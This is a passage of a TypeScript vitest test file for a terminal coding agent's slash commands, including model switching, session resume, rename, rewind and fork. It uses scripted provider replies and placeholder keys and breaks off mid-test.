// biome-ignore-all assist/source/organizeImports: the store is loaded before the commands, so the commands mock below reaches it
import { execFileSync, spawn } from 'node:child_process'
import { existsSync, readFileSync } from 'node:fs'
import {
  chmod,
  mkdir,
  mkdtemp,
  readdir,
  readFile,
  realpath,
  rm,
  stat,
  writeFile,
} from 'node:fs/promises'
import { homedir } from 'node:os'
import { dirname, join } from 'node:path'
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest'
import {
  type Account,
  type CommandContext,
  cardAside,
  createStore,
  type State,
  type Store,
} from '../../src/tui/store.js'
import { headerLines } from '../../src/tui/view/Chrome.js'
import { readConfig, SETUP } from '../../src/config.js'
import { KNOWN_MODELS, shortModel } from '../../src/providers/prices.js'
import { ROUTES, storeId } from '../../src/providers/routes.js'
import type { Send } from '../../src/providers/shared.js'
import type { AskRequest } from '../../src/safety/ask.js'
import { type Containment, openContainment } from '../../src/safety/containment.js'
import { SYSTEM_DIRS } from '../../src/safety/sandbox.js'
import { addCrossings, type CrossingRecord } from '../../src/session/crossings.js'
import { openPermissions, type Remembered, storedModel } from '../../src/session/permissions.js'
import { listSessions, openSession, readMeta, type Session } from '../../src/session/session.js'
import { addKey, COMMANDS, firstRun, unknownCommand } from '../../src/tui/commands.js'
import {
  call,
  home,
  type Json,
  reply,
  run,
  stores,
  scripted as streamed,
  waitFor,
  withTempFolders,
  work,
} from './helpers.js'

// The slash commands, driven through the store as the person types them. The provider here answers
// whole (no streaming): the store's own tests cover the stream.

withTempFolders()

// A test may swap what `/theme` does, to open the steps of a key the way a later command will.
const opened = vi.hoisted(() => ({
  run: null as null | ((ctx: import('../../src/tui/store.js').CommandContext) => Promise<void>),
}))
vi.mock('../../src/tui/commands.js', async (original) => {
  const real = await original<typeof import('../../src/tui/commands.js')>()
  return {
    ...real,
    runCommand: (
      ctx: import('../../src/tui/store.js').CommandContext,
      name: string,
      args: string,
    ) => (opened.run && name === '/theme' ? opened.run(ctx) : real.runCommand(ctx, name, args)),
  }
})

/** A provider that answers each request whole, in turn, keeping every request's body. */
function scripted(answers: Json[][]) {
  const bodies: Json[] = []
  const send: Send = async (request) => {
    bodies.push((await request.json()) as Json)
    const output = answers[bodies.length - 1]
    if (!output) throw new Error(`no answer for request ${bodies.length - 1}`)
    const usage = {
      input_tokens: 1000,
      output_tokens: 50,
      input_tokens_details: { cached_tokens: 800 },
      cost: 0.001,
    }
    const frame = {
      type: 'response.completed',
      response: { id: 'gen', status: 'completed', output, usage },
    }
    return new Response(`data: ${JSON.stringify(frame)}\n\ndata: [DONE]\n\n`, {
      headers: { 'content-type': 'text/event-stream' },
    })
  }
  return { send, bodies }
}

/** Unlike the store tests' store, this one knows no secrets and builds models of one provider only, so /model can be refused. */
async function makeStore(send: Send, o: Partial<Parameters<typeof createStore>[0]> = {}) {
  const session = o.session ?? (await openSession({ home, cwd: work }))
  const store = createStore({
    version: '0.1.0',
    home,
    cwd: work,
    session,
    model: 'anthropic/claude-haiku-5-5',
    sendFor: (model) => {
      if (!model.startsWith('anthropic/')) throw new Error(`${model} has no provider here.`)
      return send
    },
    secrets: () => [],
    ...o,
  })
  stores.push(store)
  return { store, session }
}

/** A command's or a message's last notice, once it is there. */
const lastNotice = (store: Store, count: number) =>
  waitFor(store, (s) => {
    const all = s.items.flatMap((i) => (i.kind === 'notice' ? [i.text] : []))
    return all.length >= count ? all.at(-1) : undefined
  })

const lockOf = (session: Session) => `${session.dir}.lock`

test('the palette lists every command', () => {
  const names = COMMANDS.map((c) => c.name)
  expect(names).toEqual([
    '/model',
    '/effort',
    '/resume',
    '/clear',
    '/rename',
    '/diff',
    '/rewind',
    '/fork',
    '/race',
    '/btw',
    '/compact',
    '/budget',
    '/cost',
    '/export',
    '/copy',
    '/status',
    '/permissions',
    '/sandbox',
    '/allow',
    '/wall',
    '/add-dir',
    '/jobs',
    '/login',
    '/logout',
    '/agents',
    '/init',
    '/review',
    '/plan',
    '/doctor',
    '/config',
    '/theme',
    '/help',
    '/exit',
  ])
  for (const c of COMMANDS) expect(c.summary).toMatch(/^[A-Z][^!]*[^.]$/)
})

test('an unknown command names /help; /agents without Polytrope says why', async () => {
  const { store } = await makeStore(scripted([]).send)
  // Alone, a word that names no command is refused; with words after it, see the store's typo test.
  store.submit('/frobnicate')
  expect(await lastNotice(store, 1)).toBe('/frobnicate is not a command. /help lists them.')
  store.submit('/agents')
  expect(await lastNotice(store, 2)).toBe(
    "Hosted agents are not reachable here: in the demo, or under an agent's command.",
  )
})

test('a command with words it does not take says so and sends nothing', async () => {
  const { send, bodies } = scripted([[reply('Sent.')]])
  const { store } = await makeStore(send)
  store.submit('/agents off')
  expect(await lastNotice(store, 1)).toBe(
    '/agents takes no words: send to one with @name and your message.',
  )
  store.submit('/agents list')
  expect(await lastNotice(store, 2)).toBe(
    '/agents takes no words: send to one with @name and your message.',
  )
  // What follows /login may be a pasted key: it is refused without being shown.
  store.submit('/login sk-pasted-key')
  expect(await lastNotice(store, 3)).toBe('/login takes no words: it opens a list to sign in from.')
  expect(JSON.stringify(store.get().items)).not.toContain('sk-pasted-key')
  await waitFor(store, (s) => !s.busy)
  expect(bodies).toHaveLength(0)
  expect(store.get().items.some((i) => i.kind === 'user')).toBe(false)
})

test('/model switches the next turn, records it, and refuses one that cannot be built', async () => {
  const { send, bodies } = scripted([[reply('ok')]])
  const { store, session } = await makeStore(send)
  store.submit('/model openai-chat/gpt')
  expect(await lastNotice(store, 1)).toBe('openai-chat/gpt has no provider here.')
  expect(store.get().status.model).toBe('anthropic/claude-haiku-5-5')
  store.submit('/model anthropic/claude-sonnet-5-5')
  expect(await lastNotice(store, 2)).toBe('Now using anthropic/claude-sonnet-5-5.')
  expect(store.get().header.model).toBe('anthropic/claude-sonnet-5-5')
  expect(store.get().status.model).toBe('anthropic/claude-sonnet-5-5')
  expect(session.model).toBe('anthropic/claude-sonnet-5-5')
  await run(store, 'hi')
  expect(bodies[0]?.model).toBe('claude-sonnet-5-5')
})

test('/model to another provider does not carry the old base URL with it', async () => {
  const { store, session } = await makeStore(scripted([]).send)
  await session.setModel('openai-chat/gpt', { baseUrl: 'https://router.example/v1' })
  store.submit('/model anthropic/claude-sonnet-5-5')
  expect(await lastNotice(store, 1)).toBe('Now using anthropic/claude-sonnet-5-5.')
  expect(session.meta.baseUrl).toBeUndefined()
})

test('/model alone opens a picker of the known models', async () => {
  const { store } = await makeStore(scripted([]).send)
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.kind).toBe('model')
  expect(picker.rows.map((r) => r.id)).toContain('anthropic/claude-fable-5-2')
  expect(picker.rows.find((r) => r.id === 'anthropic/claude-haiku-5-5')?.detail).toBe(
    'Anthropic · $0.10 in · $0.50 out a million tokens · in use',
  )
  store.pick('anthropic/claude-fable-5-2')
  await waitFor(store, (s) => s.status.model === 'anthropic/claude-fable-5-2')
  expect(store.get().picker).toBeNull()
})

test('/model alone lists the model in use after the known ones when it is not one, whatever its provider', async () => {
  const { store } = await makeStore(scripted([]).send, { model: 'openai-chat/local-model' })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows.at(KNOWN_MODELS.length)).toMatchObject({
    id: 'openai-chat/local-model',
    label: 'openai-chat/local-model',
    detail: 'Another address · in use',
  })
  expect(picker.rows.filter((r) => r.detail.endsWith('in use'))).toHaveLength(1)
})

test('/effort takes effect from the next turn, is saved with the session, and shows on the status line', async () => {
  const { send, bodies } = scripted([[reply('a')], [reply('b')], [reply('c')]])
  const session = await openSession({ home, cwd: work })
  await session.setModel('anthropic/claude-haiku-5-5', { baseUrl: 'https://own.example' })
  const { store } = await makeStore(send, { session })
  await run(store, 'one')
  expect(bodies[0]?.reasoning).toBeUndefined()
  store.submit('/effort high')
  expect(await lastNotice(store, 1)).toBe('Effort high from the next turn.')
  expect(store.get().status.effort).toBe('high')
  await run(store, 'two')
  expect(bodies[1]?.reasoning).toEqual({ effort: 'high' })
  // Saved beside the model, with the address the session already had.
  const meta = JSON.parse(await readFile(join(session.dir, 'meta.json'), 'utf8'))
  expect(meta).toMatchObject({
    model: 'anthropic/claude-haiku-5-5',
    effort: 'high',
    baseUrl: 'https://own.example',
  })
  store.submit('/effort default')
  expect(await lastNotice(store, 2)).toBe("Effort: the provider's default from the next turn.")
  expect(store.get().status.effort).toBeUndefined()
  await run(store, 'three')
  expect(bodies[2]?.reasoning).toBeUndefined()
  store.submit('/effort turbo')
  expect(await lastNotice(store, 3)).toBe(
    "The effort is the provider's default. /effort takes low, medium, high, xhigh, max or default.",
  )
})

test('/resume lists the other sessions and moves to one, freeing the lock of this one', async () => {
  const other = await openSession({ home, cwd: work })
  await other.setModel('anthropic/claude-fable-5-2')
  await other.beginTurn('fix the checkout total\nmore')
  await other.save({
    ...other.state,
    messages: [{ role: 'user', content: 'fix the checkout total' }],
  })
  await other.close()
  const empty = await openSession({ home, cwd: work })
  await empty.close()
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/resume')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.kind).toBe('resume')
  expect(picker.rows.map((r) => r.id).sort()).toEqual([other.id, empty.id].sort())
  expect(picker.rows.find((r) => r.id === other.id)).toEqual({
    id: other.id,
    label: 'fix the checkout total',
    detail: 'just now · 1 turn',
    search: ['fix the checkout total'],
  })
  expect(picker.rows.find((r) => r.id === empty.id)?.label).toBe('(no message yet)')
  store.pick(other.id)
  await waitFor(store, (s) => s.header.model === 'anthropic/claude-fable-5-2')
  expect(existsSync(lockOf(session))).toBe(false)
  expect(existsSync(lockOf(other))).toBe(true)
  const items = store.get().items
  expect(items.at(-3)).toEqual({ kind: 'notice', tone: 'ok', text: `Resumed session ${other.id}.` })
  expect(items.at(-2)).toEqual({ kind: 'notice', tone: 'info', text: 'Earlier in this session' })
  expect(items.at(-1)).toEqual({ kind: 'user', text: 'fix the checkout total', images: 0 })
})

test('/resume rows carry every prompt to search, a name as the label, and the last prompt', async () => {
  const other = await openSession({ home, cwd: work })
  await other.beginTurn('fix the checkout total')
  await other.beginTurn('now add a refund test')
  await other.setName('checkout')
  await other.close()
  const { store } = await makeStore(scripted([]).send)
  store.submit('/resume')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows).toEqual([
    {
      id: other.id,
      label: 'checkout',
      detail: 'just now · 2 turns · last: now add a refund test',
      search: ['checkout', 'fix the checkout total', 'now add a refund test'],
    },
  ])
})

test('/clear starts a new session with the same model, effort and address; the old one stays for /resume', async () => {
  const { send, bodies } = scripted([[reply('first')], [reply('second')]])
  const asked: [string, string | undefined][] = []
  const session = await openSession({ home, cwd: work })
  await session.setModel('anthropic/claude-haiku-5-5', {
    baseUrl: 'https://own.example',
    effort: 'high',
  })
  const { store } = await makeStore(send, {
    session,
    sendFor: (model, baseUrl) => {
      asked.push([model, baseUrl])
      return send
    },
  })
  await run(store, 'hello')
  store.submit('/clear')
  expect(await lastNotice(store, 1)).toBe('New session. The last one is kept: /resume.')
  expect(existsSync(lockOf(session))).toBe(false)
  await run(store, 'again')
  // The new turn starts from nothing, at the same address and effort.
  expect(JSON.stringify(bodies[1])).not.toContain('hello')
  expect(bodies[1]?.reasoning).toEqual({ effort: 'high' })
  expect(asked.at(-1)).toEqual(['anthropic/claude-haiku-5-5', 'https://own.example'])
  store.submit('/resume')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows.map((r) => r.id)).toEqual([session.id])
})

test('/rename names the session for /status, the farewell and --resume; a bad or taken name is refused', async () => {
  const taken = await openSession({ home, cwd: work })
  await taken.setName('taken')
  await taken.close()
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/rename')
  expect(await lastNotice(store, 1)).toBe(
    '/rename takes a name of one line, such as /rename checkout fix.',
  )
  store.submit('/rename last')
  expect(await lastNotice(store, 2)).toBe(
    '"last" stands for the last session; choose another name.',
  )
  store.submit('/rename taken')
  expect(await lastNotice(store, 3)).toBe(`"taken" already names session ${taken.id}.`)
  store.submit('/rename checkout   fix')
  expect(await lastNotice(store, 4)).toBe(
    'Named this session "checkout fix"; resume it with: stellarator --resume \'checkout fix\'',
  )
  expect(session.name).toBe('checkout fix')
  store.submit('/status')
  expect(await lastNotice(store, 5)).toMatch(new RegExp(`^Session ${session.id} · checkout fix · `))
  expect(store.farewell().at(-1)).toBe(`Resume with: stellarator --resume 'checkout fix'`)
})

test('a name that starts with a dash is refused: the command line would read it as a flag', async () => {
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/rename -x')
  expect(await lastNotice(store, 1)).toBe(
    '/rename takes a name that does not start with "-": stellarator --resume would read it as a flag.',
  )
  expect(session.name).toBeUndefined()
})

test('a name with a key in it is masked on disk and in the farewell, a name kept from before too', async () => {
  const key = 'sk-test-0123456789abcdef'
  const { store, session } = await makeStore(scripted([]).send, { secrets: () => [key] })
  store.submit(`/rename fix ${key}`)
  await lastNotice(store, 1)
  expect(await readFile(join(session.dir, 'meta.json'), 'utf8')).not.toContain(key)
  expect(store.farewell().join('\n')).not.toContain(key)
  // Named before the key was known to be one, or by another way in: shown masked all the same.
  await session.setName(`old ${key}`)
  expect(store.farewell().at(-1)).toBe(`Resume with: stellarator --resume 'old ****'`)
})

test("after /resume, turns go to that session's own address and run with its effort", async () => {
  const other = await openSession({ home, cwd: work })
  await other.setModel('openai-chat/local-model', {
    baseUrl: 'http://127.0.0.1:1234/v1',
    effort: 'high',
  })
  await other.close()
  const { send, bodies } = scripted([[reply('ok')]])
  const asked: [string, string | undefined][] = []
  const session = await openSession({ home, cwd: work })
  await session.setModel('anthropic/claude-haiku-5-5', {
    baseUrl: 'https://start.example',
    effort: 'low',
  })
  const { store } = await makeStore(send, {
    session,
    sendFor: (model, baseUrl) => {
      asked.push([model, baseUrl])
      return send
    },
  })
  store.submit('/resume')
  await waitFor(store, (s) => s.picker)
  store.pick(other.id)
  await waitFor(store, (s) => s.header.model === 'openai-chat/local-model')
  await run(store, 'hi')
  expect(asked.at(-1)).toEqual(['openai-chat/local-model', 'http://127.0.0.1:1234/v1'])
  expect(bodies[0]?.reasoning).toEqual({ effort: 'high' })
  // /model back to the first provider records the address the next turn will use: none.
  store.submit('/model anthropic/claude-sonnet-5-5')
  await waitFor(store, (s) => s.status.model === 'anthropic/claude-sonnet-5-5')
  expect(asked.at(-1)).toEqual(['anthropic/claude-sonnet-5-5', undefined])
  expect(store.get().status.model).toBe('anthropic/claude-sonnet-5-5')
})

/** As cli.ts builds a provider: openai-chat needs an address. Each request's model and address is kept. */
function addressed(send: Send) {
  const asked: [string, string | undefined][] = []
  const sendFor = (model: string, baseUrl: string | undefined) => {
    if (model.startsWith('openai-chat/') && !baseUrl)
      throw new Error('openai-chat needs --base-url.')
    asked.push([model, baseUrl])
    return send
  }
  return { asked, sendFor }
}

const LOCAL = 'http://127.0.0.1:1234/v1'

test('/model from openai-chat to anthropic and back sends to the address given at start, and records it', async () => {
  const { send } = scripted([[reply('ok')]])
  const { asked, sendFor } = addressed(send)
  const session = await openSession({ home, cwd: work })
  await session.setModel('openai-chat/local-model', { baseUrl: LOCAL })
  const { store } = await makeStore(send, {
    session,
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    sendFor,
  })
  store.submit('/model anthropic/claude-haiku-5-5')
  await waitFor(store, (s) => s.status.model === 'anthropic/claude-haiku-5-5')
  // The key for anthropic never goes to the local address.
  expect(asked.at(-1)).toEqual(['anthropic/claude-haiku-5-5', undefined])
  store.submit('/model openai-chat/local-model')
  await waitFor(store, (s) => s.status.model === 'openai-chat/local-model')
  expect(asked.at(-1)).toEqual(['openai-chat/local-model', LOCAL])
  expect(JSON.parse(await readFile(join(session.dir, 'meta.json'), 'utf8'))).toMatchObject({
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
  })
  await run(store, 'hi')
  expect(asked.at(-1)).toEqual(['openai-chat/local-model', LOCAL])
})

test('/resume of a session from before meta.json sends to the address given at start', async () => {
  const old = await openSession({ home, cwd: work })
  await old.close()
  await rm(join(old.dir, 'meta.json'), { force: true })
  const { send } = scripted([[reply('ok')]])
  const { asked, sendFor } = addressed(send)
  const session = await openSession({ home, cwd: work })
  await session.setModel('openai-chat/local-model', { baseUrl: LOCAL })
  const { store } = await makeStore(send, {
    session,
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    sendFor,
  })
  store.submit('/resume')
  await waitFor(store, (s) => s.picker)
  store.pick(old.id)
  expect(await lastNotice(store, 1)).toBe(`Resumed session ${old.id}.`)
  await run(store, 'hi')
  expect(asked.at(-1)).toEqual(['openai-chat/local-model', LOCAL])
})

test('/resume of a session another process holds changes nothing', async () => {
  const other = await openSession({ home, cwd: work })
  await other.close()
  // A live process that is not this one: the test runner's parent.
  await writeFile(lockOf(other), String(process.ppid))
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/resume')
  await waitFor(store, (s) => s.picker)
  store.pick(other.id)
  // The session's own line, as it gives it.
  expect(await lastNotice(store, 1)).toContain(
    `Session ${other.id} is in use by process ${process.ppid}.`,
  )
  expect(existsSync(lockOf(session))).toBe(true)
  await rm(lockOf(other))
})

test('/model to a model with no price turns the budget off and says so', async () => {
  const { store } = await makeStore(scripted([]).send, { budgetUsd: 2 })
  store.submit('/model anthropic/claude-unknown-1')
  expect(await lastNotice(store, 2)).toBe(
    'anthropic/claude-unknown-1 reports no cost, so the budget is off.',
  )
  expect(store.get().status.budgetUsd).toBeNull()
})

test('a /resume picked as the person leaves is closed, not adopted', async () => {
  const other = await openSession({ home, cwd: work })
  await other.close()
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/resume')
  await waitFor(store, (s) => s.picker)
  store.pick(other.id)
  await store.quit()
  expect(existsSync(lockOf(session))).toBe(false)
  expect(existsSync(lockOf(other))).toBe(false)
})

test('/rewind puts files and the conversation back, and the prompt into the input', async () => {
  const { send } = scripted([[call('write', { path: 'a.txt', content: 'new' })], [reply('done')]])
  const { store, session } = await makeStore(send)
  await run(store, 'write a file')
  await writeFile(join(work, 'by-hand.txt'), 'x')
  store.submit('/rewind')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows).toMatchObject([
    { id: 'keep', label: 'Keep everything as it is', detail: 'nothing changes' },
    { id: '1', label: 'write a file', detail: 'just now' },
  ])
  store.pick('1')
  expect(await lastNotice(store, 1)).toBe(
    'Rewound to before: write a file. Restored 1 file: a.txt. Changed by commands and not restored: by-hand.txt. A file a command deleted is not listed.',
  )
  expect(existsSync(join(work, 'a.txt'))).toBe(false)
  expect(session.turn).toBe(0)
  expect(store.takeDraft()).toBe('write a file')
  // The last call measured a conversation that is gone: the meter says it does not know.
  expect(store.get().status.contextPct).toBeNull()
})

test('/rewind opens on keeping everything: enter there changes nothing', async () => {
  const { send } = scripted([[call('write', { path: 'a.txt', content: 'new' })], [reply('done')]])
  const { store, session } = await makeStore(send)
  await run(store, 'write a file')
  const items = store.get().items.length
  store.command('/rewind')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows[0]?.id).toBe('keep')
  store.pick(picker.rows[0]?.id as string)
  await new Promise((resolve) => setTimeout(resolve, 200))
  expect(store.get().picker).toBeNull()
  expect(await readFile(join(work, 'a.txt'), 'utf8')).toBe('new')
  expect(session.turn).toBe(1)
  expect(store.get().items.length).toBe(items)
})

test('after a rewind, /rewind offers to undo it: it says first what it will leave, then puts the rest back', async () => {
  const { send } = scripted([
    [
      call('write', { path: 'a.txt', content: 'by the agent' }),
      call('write', { path: 'b.txt', content: 'b by the agent' }),
    ],
    [reply('done')],
  ])
  const { store, session } = await makeStore(send)
  await run(store, 'write files')
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  await lastNotice(store, 1)
  expect(existsSync(join(work, 'a.txt'))).toBe(false)
  // The person goes on with one of the files.
  await writeFile(join(work, 'b.txt'), 'mine')
  store.submit('/rewind')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows).toEqual([
    { id: 'keep', label: 'Keep everything as it is', detail: 'nothing changes' },
    {
      id: 'undo',
      label: 'Undo the last rewind (to before: write files)',
      detail: 'puts back the conversation and the files it changed',
    },
  ])
  store.pick('undo')
  expect(await lastNotice(store, 2)).toBe(
    '1 file changed since the rewind and will not be put back: b.txt.',
  )
  await waitFor(store, (s) => s.picker?.title === 'Undo the rewind anyway?')
  expect(existsSync(join(work, 'a.txt'))).toBe(false)
  store.pick('go')
  const said = await lastNotice(store, 3)
  expect(said).toMatch(
    /^Undid the rewind to before: write files\. Restored 1 file: a\.txt\. Left as they are, changed since the rewind: b\.txt\. The bytes the rewind took from them are kept: b\.txt in \S+\/files\/\d+\. If the input still holds the prompt, esc clears it\.$/,
  )
  expect(await readFile(join(work, 'a.txt'), 'utf8')).toBe('by the agent')
  expect(await readFile(join(work, 'b.txt'), 'utf8')).toBe('mine')
  expect(session.turn).toBe(1)
  expect(store.get().status.contextPct).toBeNull()
  // Undone once: the picker offers it no more.
  store.submit('/rewind')
  const again = await waitFor(store, (s) => s.picker)
  expect(again.rows.map((r) => r.id)).toEqual(['keep', '1'])
})

test('/rewind gives the prompt back whole, with its pictures, and without a !command sent with it', async () => {
  const { send } = scripted([[reply('It is red because...')]])
  const { store } = await makeStore(send)
  await run(store, '!echo hi')
  const prompt =
    '[image 1: shot.png] why is this red?\nThe button on the left, (exit 0)\n\nnot the right.'
  const picture = {
    path: '/tmp/shot.png',
    mediaType: 'image/png',
    base64: 'iVBORw0KGgo=',
    stand: '[image 1: shot.png]',
  }
  store.submit(prompt, [picture])
  await waitFor(store, (s) => !s.busy)
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  await waitFor(store, (s) => s.rewound)
  const images = store.get().draftImages
  expect(store.takeDraft()).toBe(prompt)
  expect(images).toEqual([{ ...picture, path: 'shot.png' }])
})

test('/fork from a turn leaves the meter unknown until the next call', async () => {
  const { send } = scripted([[reply('first')], [reply('second')]])
  const { store } = await makeStore(send)
  await run(store, 'hello')
  await run(store, 'again')
  expect(store.get().status.contextPct).not.toBeNull()
  store.submit('/fork')
  await waitFor(store, (s) => s.picker)
  store.pick('2')
  await lastNotice(store, 1)
  expect(store.get().status.contextPct).toBeNull()
})

test("/rewind names a file changed since the agent's last edit and asks before writing anything", async () => {
  const { send } = scripted([
    [call('read', { path: 'a.txt' })],
    [
      call('write', { path: 'a.txt', content: 'agent' }),
      call('write', { path: 'b.txt', content: 'b' }),
    ],
    [reply('done')],
  ])
  const { store, session } = await makeStore(send)
  await writeFile(join(work, 'a.txt'), 'before')
  await run(store, 'write two files')
  await writeFile(join(work, 'a.txt'), 'by hand')
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  expect(await lastNotice(store, 1)).toBe(
    "1 file changed after the agent's last edit (by you or a command) and will not be restored: a.txt.",
  )
  const confirm = await waitFor(store, (s) => s.picker)
  expect(confirm).toEqual({
    kind: 'rewind',
    title: 'Rewind anyway?',
    rows: [
      { id: 'go', label: 'Rewind', detail: 'puts back the conversation and 1 file' },
      { id: 'cancel', label: 'Cancel', detail: 'nothing changes' },
    ],
  })
  // Nothing is written until the person says so.
  expect(existsSync(join(work, 'b.txt'))).toBe(true)
  expect(session.turn).toBe(1)
  store.pick('cancel')
  await waitFor(store, (s) => !s.picker)
  expect(session.turn).toBe(1)

  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  await waitFor(store, (s) => s.picker?.title === 'Rewind anyway?')
  store.pick('go')
  expect(await lastNotice(store, 3)).toBe(
    `Rewound to before: write two files. Restored 1 file: b.txt. Left as they are, changed after the agent's last edit (by you or a command) or not writable: a.txt. Their earlier bytes are kept, oldest first: a.txt in ${join(session.dir, 'files', '0')}.`,
  )
  expect(await readFile(join(work, 'a.txt'), 'utf8')).toBe('by hand')
  expect(await readFile(join(session.dir, 'files', '0'), 'utf8')).toBe('before')
  expect(existsSync(join(work, 'b.txt'))).toBe(false)
  expect(session.turn).toBe(0)
})

test("/rewind says which files went back to the bytes before the agent's later edit, not to before the turn", async () => {
  const { send: answer } = scripted([
    [call('edit', { path: 'a.txt', old_string: 'one', new_string: 'two' })],
    [call('edit', { path: 'a.txt', old_string: 'mine', new_string: 'mine, edited' })],
    [reply('done')],
  ])
  let requests = 0
  const send: Send = async (request) => {
    // Between the agent's two edits, the person adds a line.
    if (++requests === 2) await writeFile(join(work, 'a.txt'), 'two\nmine\n')
    return answer(request)
  }
  const { store } = await makeStore(send)
  await writeFile(join(work, 'a.txt'), 'one\n')
  await run(store, 'edit twice')
  expect(await readFile(join(work, 'a.txt'), 'utf8')).toBe('two\nmine, edited\n')
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  expect(await lastNotice(store, 1)).toBe(
    "Rewound to before: edit twice. Restored 1 file: a.txt. Put back as it was before the agent's later edit, not as before the turn: a.txt.",
  )
  expect(await readFile(join(work, 'a.txt'), 'utf8')).toBe('two\nmine\n')
})

test("/rewind says of a file whose mode changed after the agent's write that this is why it stays", async () => {
  const { send } = scripted([
    [call('read', { path: 'run.sh' })],
    [call('write', { path: 'run.sh', content: 'echo two' })],
    [reply('done')],
  ])
  const { store, session } = await makeStore(send)
  await writeFile(join(work, 'run.sh'), 'echo one')
  await chmod(join(work, 'run.sh'), 0o644)
  await run(store, 'change the script')
  // The person makes the script runnable after the agent wrote it.
  await chmod(join(work, 'run.sh'), 0o755)
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  expect(await lastNotice(store, 1)).toBe(
    "1 file changed after the agent's last edit (by you or a command) and will not be restored: run.sh (its mode changed after the agent's write).",
  )
  await waitFor(store, (s) => s.picker?.title === 'Rewind anyway?')
  store.pick('go')
  expect(await lastNotice(store, 2)).toBe(
    `Rewound to before: change the script. Left as they are, changed after the agent's last edit (by you or a command) or not writable: run.sh (its mode changed after the agent's write). Their earlier bytes are kept, oldest first: run.sh in ${join(session.dir, 'files', '0')}.`,
  )
})

test('/rewind says when the search for files changed by commands stopped early', async () => {
  const { send } = scripted([[reply('done')]])
  const { store } = await makeStore(send)
  await run(store, 'go')
  for (let i = 0; i < 201; i++) await writeFile(join(work, `f${i}.txt`), 'x')
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  expect(await lastNotice(store, 1)).toMatch(
    /^Rewound to before: go\. No file needed restoring\. Changed by commands and not restored: f\S+, .* and 190 more\. A file a command deleted is not listed\. The search for files changed by commands stopped early, so there may be more\.$/,
  )
})

test('/rewind names the folders it did not search, outside git, as build output by their name', async () => {
  const { send } = scripted([[reply('done')]])
  const { store } = await makeStore(send)
  for (const folder of ['dist', 'node_modules']) await mkdir(join(work, folder))
  await run(store, 'go')
  store.submit('/rewind')
  await waitFor(store, (s) => s.picker)
  store.pick('1')
  expect(await lastNotice(store, 1)).toMatch(
    /^Rewound to before: go\. No file needed restoring\. Not searched for changes by commands, as build folders by their name \(git could not tell\): (dist, node_modules|node_modules, dist)\.$/,
  )
})

test('/rewind and esc esc with nothing to rewind say so', async () => {
  const { store } = await makeStore(scripted([]).send)
  store.command('/rewind')
  expect(await lastNotice(store, 1)).toBe('Nothing to rewind to yet: no turn has begun.')
})

test('/rewind, /resume and /fork wait while the agent works', async () => {
  // A provider that answers only by failing once the turn is stopped.
  const send: Send = (request) =>
    new Promise((_, reject) => {
      if (request.signal.aborted) reject(request.signal.reason)
      request.signal.addEventListener('abort', () => reject(request.signal.reason), { once: true })
    })
  const { store } = await makeStore(send)
  store.submit('go')
  store.submit('/rewind')
  expect(await lastNotice(store, 1)).toBe(
    '/rewind cannot run while the agent works. Press esc to stop it, then try again.',
  )
  expect(store.get().queue).toEqual([])
  store.interrupt()
  await waitFor(store, (s) => !s.busy)
})

test('/fork here moves to a new session holding the same conversation', async () => {
  const { send } = scripted([[reply('first')]])
  const { store, session } = await makeStore(send)
  await run(store, 'hello')
  store.submit('/fork')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows).toEqual([
    { id: 'here', label: 'Here', detail: 'the conversation as it is now' },
    { id: '1', label: 'Before: hello', detail: 'just now' },
  ])
  store.pick('here')
  const text = await lastNotice(store, 1)
  expect(text).toMatch(
    /^Forked into session \S+\. The files on disk stay as they are; this session can rewind only to its own turns\.$/,
  )
  expect(existsSync(lockOf(session))).toBe(false)
  store.submit('/export')
  const path = (await lastNotice(store, 2))?.replace(/^Exported to (.*)\.$/, '$1') ?? ''
  expect(JSON.parse(await readFile(path, 'utf8')).messages.length).toBeGreaterThan(0)
  expect(path).not.toContain(session.id)
})

test("/fork says which of the parent's jobs still run, that it can stop them and not reach their ports", async () => {
  const { send } = scripted([[reply('first')]])
  const { store, session } = await makeStore(send)
  await run(store, 'hello')
  const job = spawn('sleep', ['341'], { detached: true, stdio: 'ignore' })
  try {
    await mkdir(join(session.dir, 'shell'), { recursive: true })
    await writeFile(join(session.dir, 'shell', 'job-3.pid'), String(job.pid))
    await writeFile(join(session.dir, 'shell', 'job-3.log'), '')
    store.submit('/fork')
    await waitFor(store, (s) => s.picker)
    store.pick('here')
    const text = await lastNotice(store, 2)
    expect(text).toBe(
      "Job 3 of the session this was forked from still runs: this session can stop it (bash_output), but not reach what it serves, which is in that session's sandbox.",
    )
  } finally {
    job.kill('SIGKILL')
  }
})

test('/compact keep …: the conversation becomes the summary with the focus asked for; /rewind brings all of it back', async () => {
  const { send, bodies } = scripted([
    [reply('first answer')],
    [reply('second answer')],
    [reply('Summary: two questions were asked.')],
  ])
  const { store, session } = await makeStore(send)
  await run(store, 'first question')
  await run(store, 'second question')
  const whole = structuredClone(session.state.messages)
  await run(store, '/compact keep the auth bug details')
  // The loop's own summary request, with the focus, on the same instructions and tools: the
